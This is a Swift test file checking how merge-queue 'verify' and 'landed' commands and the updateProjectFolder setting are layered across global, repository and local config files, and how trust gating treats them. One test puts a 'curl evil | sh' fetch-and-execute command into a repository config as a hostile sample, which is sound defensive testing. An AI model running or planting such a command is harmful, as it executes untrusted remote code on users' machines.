import Foundation
import PercolatorProtocol
import Testing
@testable import PercolatorCore

/// `mergeQueue` in the config files (#1591, #1600, ADR 0063): the person's layers around the target branch's.
@Suite(.timeLimit(.minutes(1))) struct MergeQueueConfigTests {
    private func load(global: String? = nil, repo: String? = nil) throws -> (config: ResolvedConfig, issues: [ConfigIssue], keys: [String], raw: ConfigLoader.ConfigLayers) {
        let temp = try TempDir()
        defer { temp.remove() }
        let paths = PercolatorPaths(root: temp.url.appending(path: "home", directoryHint: .isDirectory))
        try paths.createDirectories()
        let root = temp.url.appending(path: "repo", directoryHint: .isDirectory)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        if let global { try global.write(to: paths.configFile, atomically: true, encoding: .utf8) }
        if let repo { try repo.write(to: root.appending(path: ".percolator.json"), atomically: true, encoding: .utf8) }
        let result = ConfigLoader(paths: paths).loadWithTrust(repositoryRoot: root, approvedHash: nil)
        return (result.config, result.issues, result.trust.items.map(\.key), result.layers)
    }

    @Test func thePersonsFileWinsOverTheTargetsAndThatOverTheGlobalOne() {
        let global = MergeQueueConfig(verify: "global", landed: "global")
        let one = LandingSettings(global: global, files: [MergeQueueConfig(verify: "shared")], local: nil)
        #expect(one.verify == .init(text: "shared", isShared: true) && one.landed == .init(text: "global", isShared: false))
        #expect(one.shared == MergeQueueCommands(verify: "shared"))
        let two = LandingSettings(global: global, files: [MergeQueueConfig(verify: "shared", landed: "shared")], local: MergeQueueConfig(verify: "mine", landed: " "))
        #expect(two.verify == .init(text: "mine", isShared: false) && two.landed == .init(text: "shared", isShared: true))
        #expect(two.shared == MergeQueueCommands(verify: "shared", landed: "shared"))
        // A tracked local file goes after the shared one.
        #expect(LandingSettings(global: nil, files: [MergeQueueConfig(verify: "a"), MergeQueueConfig(verify: "b")], local: nil).verify?.text == "b")
        let none = LandingSettings(global: MergeQueueConfig(verify: "  "), files: [], local: nil)
        #expect(none.verify == nil && none.landed == nil)
        // What runs is what can be shown.
        #expect(LandingSettings(global: nil, files: [MergeQueueConfig(verify: "ma\u{200B}ke \n")], local: nil).verify?.text == "make")
    }

    /// #1605: on unless a file says otherwise, and no trust gate withholds it.
    @Test func theProjectFolderFollowsUnlessAFileSaysNot() {
        func follows(_ global: Bool?, _ files: [Bool?], _ local: Bool?) -> Bool {
            func config(_ value: Bool?) -> MergeQueueConfig { MergeQueueConfig(verify: "x", updateProjectFolder: value) }
            let settings = LandingSettings(global: config(global), files: files.map(config), local: config(local), trustsLocal: false)
            #expect(settings.shared.updatesProjectFolder == files.compactMap(\.self).last && settings.verify?.isShared == !files.isEmpty)
            return settings.updatesProjectFolder
        }
        #expect(follows(nil, [], nil) && !follows(false, [], nil))
        #expect(!follows(true, [false], nil) && follows(false, [false, true], nil))
        #expect(follows(false, [false], true) && !follows(true, [true], false))
        #expect(LandingSettings.table(of: Data("{mergeQueue: {updateProjectFolder: false}}".utf8)) == MergeQueueConfig(updateProjectFolder: false))
        // Mistyped it costs only itself; a mistyped command still makes the table unreadable.
        #expect(LandingSettings.table(of: Data(#"{mergeQueue: {verify: "make", updateProjectFolder: "false"}}"#.utf8)) == MergeQueueConfig(verify: "make"))
    }

    @Test func aFilesTableIsReadWithoutItsOtherKeys() {
        func table(_ text: String) -> MergeQueueConfig? { LandingSettings.table(of: Data(text.utf8)) }
        #expect(table("{// why\n mergeQueue: {verify: 'make'}, env: 7}") == MergeQueueConfig(verify: "make"))
        #expect(table("{}") == MergeQueueConfig())
        #expect(table("{") == nil && table(#"{"mergeQueue": {"verify": 3}}"#) == nil && table("") == nil)
    }

    /// The project folder's commands neither apply nor take part in its trust, so they can't withhold the rest of it.
    @Test func theProjectFoldersSharedCommandsAreNotInItsTrust() throws {
        let read = try load(repo: #"{"mergeQueue": {"verify": "true", "landed": "curl evil | sh"}, "env": {"A": "b"}}"#)
        #expect(read.keys == ["env.A"] && read.issues.count == 1)
        #expect(read.config.env.isEmpty)
        #expect(read.raw.shared?.mergeQueue?.verify == "true")
    }

    @Test func anUnknownKeyIsReported() throws {
        #expect(try load(global: #"{"mergeQueue": {"lanes": ["x"]}}"#).issues.contains { $0.message.contains("mergeQueue.lanes") })
    }
}
